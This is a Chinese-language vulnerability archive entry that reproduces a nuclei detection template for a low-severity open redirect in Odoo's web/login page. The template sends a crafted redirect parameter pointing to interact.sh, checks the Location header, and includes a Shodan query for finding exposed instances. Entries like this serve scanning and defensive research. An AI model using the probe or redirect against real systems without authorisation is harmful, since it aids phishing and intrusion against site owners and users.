---
title: 'odoo-login-redirect: Reflected Odoo - Open Redirect'
cve: ''
severity: 低危
type: ''
vendor: odoo
product: Odoo
published: '2026-04-16'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/odoo-login-redirect.yaml
biupoc_url: https://poc.biu.life/ti/5qhXUqvWwkeFm3_iec_HCdHe7PU1lG_DnDPYxAwZt4lhsQ1kFyGu3WuReVzKgwk92FuYMspulce4rPGVtgjUqmig8w
references:
- https://pentest-tools.com/vulnerabilities-exploits/reflected-odoo-open-redirect_29193
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/odoo-login-redirect.yaml
- https://github.com/odoo/odoo/issues/13812
- https://sysdream.com/cve-2017-5871-odoo-url-redirection-to/
- https://pentest-tools.com/vulnerabilities-exploits/odoo-80-20160726-and-90-open-redirect_23631
- https://www.odoo.com/page/security-nonvuln-redirectors
- https://github.com/1337rokudenashi/Odoo-leq-8.0-20160726-and-9.0-Open-Redirect
---

# odoo-login-redirect: Reflected Odoo - Open Redirect

> 数据来源：[BiuPoC](https://poc.biu.life/ti/5qhXUqvWwkeFm3_iec_HCdHe7PU1lG_DnDPYxAwZt4lhsQ1kFyGu3WuReVzKgwk92FuYMspulce4rPGVtgjUqmig8w) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：低危
- **影响产品**：Odoo
- **收录日期**：2026-04-16
- **PoC 状态**：Public

## 描述

Detected an open redirect vulnerability in Odoo where the redirect parameter in web/login was abused to redirect users to an attacker-controlled external URL after the authentication flow.

## PoC

```yaml
id: odoo-login-redirect

info:
  name: Reflected Odoo - Open Redirect
  author: DhiyaneshDk
  severity: low
  description: |
    Detected an open redirect vulnerability in Odoo where the redirect parameter in web/login was abused to redirect users to an attacker-controlled external URL after the authentication flow.
  reference:
    - https://github.com/odoo/odoo/issues/13812
  metadata:
    verified: true
    max-request: 1
    shodan-query: http.component:"Odoo" html:"web/login"
  tags: redirect,odoo,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/web/login?db=asdf&redirect=http://interact.sh"

    matchers:
      - type: regex
        regex:
          - '(?m)^(?:Location\s*?:\s*?)(?:https?://|//)?(?:[a-zA-Z0-9\-_\.@]*)interact\.sh.*$'
        part: header
# digest: 4a0a00473045022041e4cbc50785fc0254af5b3914404d10e1d4d69c4176a60d5b76d64fc409f82b022100ad7b16759d427025629830eed2affb20d77dd0211a7ce3cd615417b2e460edb2:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_odoo-login-redirect-reflected-odoo-open-redirect.yaml`](../../pocs/2026/2026_odoo-login-redirect-reflected-odoo-open-redirect.yaml)


## 参考链接

- https://pentest-tools.com/vulnerabilities-exploits/reflected-odoo-open-redirect_29193
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/odoo-login-redirect.yaml
- https://github.com/odoo/odoo/issues/13812
- https://sysdream.com/cve-2017-5871-odoo-url-redirection-to/
- https://pentest-tools.com/vulnerabilities-exploits/odoo-80-20160726-and-90-open-redirect_23631
- https://www.odoo.com/page/security-nonvuln-redirectors
- https://github.com/1337rokudenashi/Odoo-leq-8.0-20160726-and-9.0-Open-Redirect
